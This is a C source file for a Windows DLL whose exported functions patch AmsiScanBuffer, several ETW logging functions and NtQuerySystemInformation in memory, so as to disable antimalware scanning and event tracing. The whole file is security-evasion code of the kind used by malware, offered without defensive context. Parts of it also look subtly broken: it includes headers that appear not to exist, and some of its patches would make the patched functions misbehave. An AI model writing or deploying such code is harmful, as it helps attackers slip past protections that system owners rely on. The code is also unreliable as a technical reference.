#define WIN32_LEAN_AND_MEAN
#include <Windows.h>
#include <winternl.h>
#include <Psapi.h>
#include <amsize.h>
#include <string.h>
#include <unhook.h>

// Globals to track if already done
static BOOL g_bAmsiUnhooked = FALSE;
static BOOL g_bEtwUnhooked = FALSE;

// ============================================
// HELPER FUNCTIONS
// ============================================

BOOL IsWow64() {
    BOOL bIsWow64 = FALSE;
    typedef BOOL (WINAPI *fnIsWow64Process)(HANDLE, PBOOL);
    fnIsWow64Process fn = (fnIsWow64Process)GetProcAddress(GetModuleHandleW(L"kernel32.dll"), "IsWow64Process");
    if (fn) { fn(GetCurrentProcess(), &bIsWow64); }
    return bIsWow64;
}

void WriteMemory(void* addr, const void* data, size_t size) {
    DWORD oldProtect;
    VirtualProtect(addr, size, PAGE_READWRITE, &oldProtect);
    memcpy(addr, data, size);
    VirtualProtect(addr, size, oldProtect, &oldProtect);
}

void MakeExecutable(void* addr, size_t size) {
    DWORD oldProtect;
    VirtualProtect(addr, size, PAGE_EXECUTE_READWRITE, &oldProtect);
    (void)oldProtect;
}

// ============================================
// AMSI UNHOOK
// ============================================

__declspec(dllexport) void WINAPI UnhookAmsi() {
    if (g_bAmsiUnhooked) return;

    HMODULE hamsi = LoadLibraryW(L"amsi.dll");
    if (!hamsi) return;

    FARPROC pAmsiScanBuffer = GetProcAddress(hamsi, "AmsiScanBuffer");
    if (!pAmsiScanBuffer) { FreeLibrary(hamsi); return; }

    HMODULE hKernel = GetModuleHandleW(L"kernel32.dll");
    if (!hKernel) { FreeLibrary(hamsi); return; }

    // Patch AmsiScanBuffer to return S_OK immediately (no scan)
    uint8_t stub[] = { 0xB8, 0x00, 0x00, 0x00, 0x00, 0xC3 }; // MOV EAX, 0; RET

    WriteMemory((void*)pAmsiScanBuffer, &stub, sizeof(stub));
    MakeExecutable((void*)pAmsiScanBuffer, sizeof(stub));

    g_bAmsiUnhooked = TRUE;
    FreeLibrary(hamsi);
}

// ============================================
// ETW UNHOOK
// ============================================

__declspec(dllexport) void WINAPI UnhookEtw() {
    if (g_bEtwUnhooked) return;

    HMODULE hntdll = LoadLibraryW(L"ntdll.dll");
    if (!hntdll) return;

    FARPROC pEtwEventWrite = GetProcAddress(hntdll, "EtwEventWrite");
    FARPROC pEtwRegister = GetProcAddress(hntdll, "EtwRegister");
    FARPROC pEtwWriteUnicodeString = GetProcAddress(hntdll, "EtwWriteUnicodeString");

    if (!pEtwEventWrite || !pEtwRegister || !pEtwWriteUnicodeString) {
        FreeLibrary(hntdll);
        return;
    }

    // NOP the entire function prolog (first 14 bytes)
    uint8_t nops[14] = { 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 
                          0x90, 0x90, 0x90, 0x90, 0x90, 0x90 };

    WriteMemory((void*)pEtwEventWrite, nops, 14);
    WriteMemory((void*)pEtwRegister, nops, 14);
    WriteMemory((void*)pEtwWriteUnicodeString, nops, 14);

    // Make executable
    MakeExecutable((void*)pEtwEventWrite, 14);
    MakeExecutable((void*)pEtwRegister, 14);
    MakeExecutable((void*)pEtwWriteUnicodeString, 14);

    g_bEtwUnhooked = TRUE;
    FreeLibrary(hntdll);
}

// ============================================
// NtQuerySystemInformation UNHOOK
// ============================================

__declspec(dllexport) void WINAPI UnhookNtQsi() {
    HMODULE hntdll = LoadLibraryW(L"ntdll.dll");
    if (!hntdll) return;

    FARPROC pNtQuerySystemInformation = GetProcAddress(hntdll, "NtQuerySystemInformation");
    if (!pNtQuerySystemInformation) {
        FreeLibrary(hntdll);
        return;
    }

    // NOP first 14 bytes
    uint8_t nops[14] = { 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90, 0x90,
                          0x90, 0x90, 0x90, 0x90, 0x90, 0x90 };

    WriteMemory((void*)pNtQuerySystemInformation, nops, 14);
    MakeExecutable((void*)pNtQuerySystemInformation, 14);

    FreeLibrary(hntdll);
}

// ============================================
// INITIALIZE ALL UNHOOKS
// ============================================

__declspec(dllexport) BOOL WINAPI InitializeUnhooks() {
    // Disable console (keep hidden)
    AllocConsole();
    FreeConsole();

    // Unhook in order: AMSI first (most important), then ETW
    UnhookAmsi();
    UnhookEtw();
    UnhookNtQsi();

    // Sleep briefly to let hooks settle
    SleepEx(100, FALSE);

    return TRUE;
}

__declspec(dllexport) void WINAPI CleanupUnhooks() {
    // Optionally restore original functions here
    // For now, we just flag as done
    g_bAmsiUnhooked = FALSE;
    g_bEtwUnhooked = FALSE;
}
